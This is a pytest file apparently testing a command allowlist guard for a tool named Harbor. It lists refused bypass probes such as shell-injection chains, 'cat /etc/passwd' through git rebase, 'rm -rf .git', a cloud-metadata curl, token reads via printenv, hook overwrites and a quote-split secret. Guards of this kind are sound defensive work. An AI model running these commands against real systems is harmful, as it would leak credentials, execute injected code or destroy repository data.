"""The allowlist of commands Harbor runs for a permission blocker; every refusal is a bypass from a PR #60 review."""

from __future__ import annotations

import pytest

from harbor.operator_guard import command_refusal, plan_command

BRANCH = "harbor/HAN-1"
REFUSED = {
    "no shell": ["git fetch origin && id", "git fetch origin; id", "adb devices | sh", "echo `id`",
                 'adb push "$HARBOR_GITHUB_TOKEN" /sdcard/t', "adb shell input text 'a;id'"],
    "never a path or assignment": ["FOO=1 git fetch origin", "./run.sh", "/usr/local/bin/gh pr view 12"],
    "delegates no file tools": ["cat key", "cp payload rc", "cp payload sub", "mv d e", "rm -rf .git", "printf x > f",
                                "printf x >> rc", "ls -la", "ln -s ../HAN-2 sib", "tar -xf a.tar --to-command=id",
                                "sleep 999999"],
    "not on Harbor's list of delegated programs": ["bash -c id", "python3 tools/x.py", "make", "npx pkg", "docker run a",
                                                   "curl http://169.254.169.254/latest/meta-data/",
                                                   "curl -o app/x https://example.com/"],
    "git is delegated only as": ['git rebase --exec "cat /etc/passwd" HEAD^', "git submodule foreach id",
                                 "git --exec-path=app status", "git -c core.sshCommand=evil fetch origin", "git status",
                                 "git fetch evil.example", "git push origin HEAD:heads/main", "git push --mirr origin",
                                 "git push -ud origin other", "git push -fu origin HEAD", "git push origin HEAD:main:",
                                 f"git push --no-verif origin HEAD:refs/heads/{BRANCH}",
                                 f"git push origin +HEAD:refs/heads/{BRANCH}",
                                 f"git push https://example.com/o/r.git HEAD:refs/heads/{BRANCH}"],
    "xcrun is delegated only": ["xcrun simctl spawn booted sh -c id"],
    "adb shell is delegated only": ["adb shell sh -c id", "adb shell am start -n x/y"],
    "is not delegated in this form": ["adb install -g app/evil.apk", "adb push /etc/hosts /sdcard/hosts",
                                      "adb push app/d.json /sdcard/d"],  # Harbor reads no worktree file
    "only adb exec-out screencap -p may redirect": ["adb logcat > app/log.txt", "adb devices > x"],
    "outside the ticket worktree": ["adb pull /sdcard/a.png ../HAN-2/a.png"],
    "git metadata": ["adb pull /sdcard/hook .git/hooks/pre-commit", "adb pull /sdcard/c .git/config"],
    "protected path": ["xcrun simctl io booted screenshot schemas/run-result.json"],
    "credential": ["adb shell input text ghp_examplesecret123456", "printenv GITHUB_TOKEN",
                   'adb shell input text "ghp_examplesecret""123456"'],  # a token split by quotes
    "prints or changes the environment": ["printenv", "env"],
    "GitHub CLI": ["gh pr merge 1 --squash"],
}
ALLOWED = [f"git push origin HEAD:refs/heads/{BRANCH}", "git fetch origin", "git fetch origin main", "adb devices",
           "adb -s emulator-5554 exec-out screencap -p > app/shot.png", "adb shell screencap -p /sdcard/shot.png",
           "adb shell input tap 100 200", "adb pull /sdcard/shot.png app/shot.png", "adb logcat -d", "adb wait-for-device", "xcrun simctl list devices booted",
           "xcrun simctl io booted screenshot app/shot.png"]


def refusal(worktree, command, cwd=None):
    return command_refusal([command], (worktree / cwd) if cwd else worktree, worktree, protected=("schemas/**",),
                           secrets=("ghp_examplesecret123456",), ticket_branch=BRANCH)


@pytest.mark.parametrize("command, why", [(command, why) for why, commands in REFUSED.items() for command in commands])
def test_bypass_probes_are_refused(tmp_path, command, why):
    result = refusal(tmp_path, command)
    assert result is not None and why in result, (command, result)


@pytest.mark.parametrize("command", ALLOWED)
def test_what_permission_blockers_need_is_allowed(tmp_path, command):
    assert refusal(tmp_path, command) is None


def test_push_needs_the_tickets_own_branch_and_paths_resolve_from_cwd(tmp_path):
    assert command_refusal(["git push origin HEAD:refs/heads/main"], tmp_path, tmp_path, ticket_branch="main")
    assert command_refusal([f"git push origin HEAD:refs/heads/{BRANCH}"], tmp_path, tmp_path)
    assert "outside the ticket worktree" in refusal(tmp_path, "adb pull /sdcard/a ../../HAN-2/a", cwd="app")
    assert "protected path: schemas/a" in refusal(tmp_path, "adb pull /sdcard/a ../schemas/a", cwd="app")
    assert plan_command("adb pull /sdcard/a.png app/a.png").output == (3, "app/a.png")
    insensitive = (tmp_path.parent / tmp_path.name.swapcase()).exists()  # macOS: SCHEMAS is schemas
    assert bool(refusal(tmp_path, "adb pull /sdcard/a SCHEMAS/a")) == insensitive
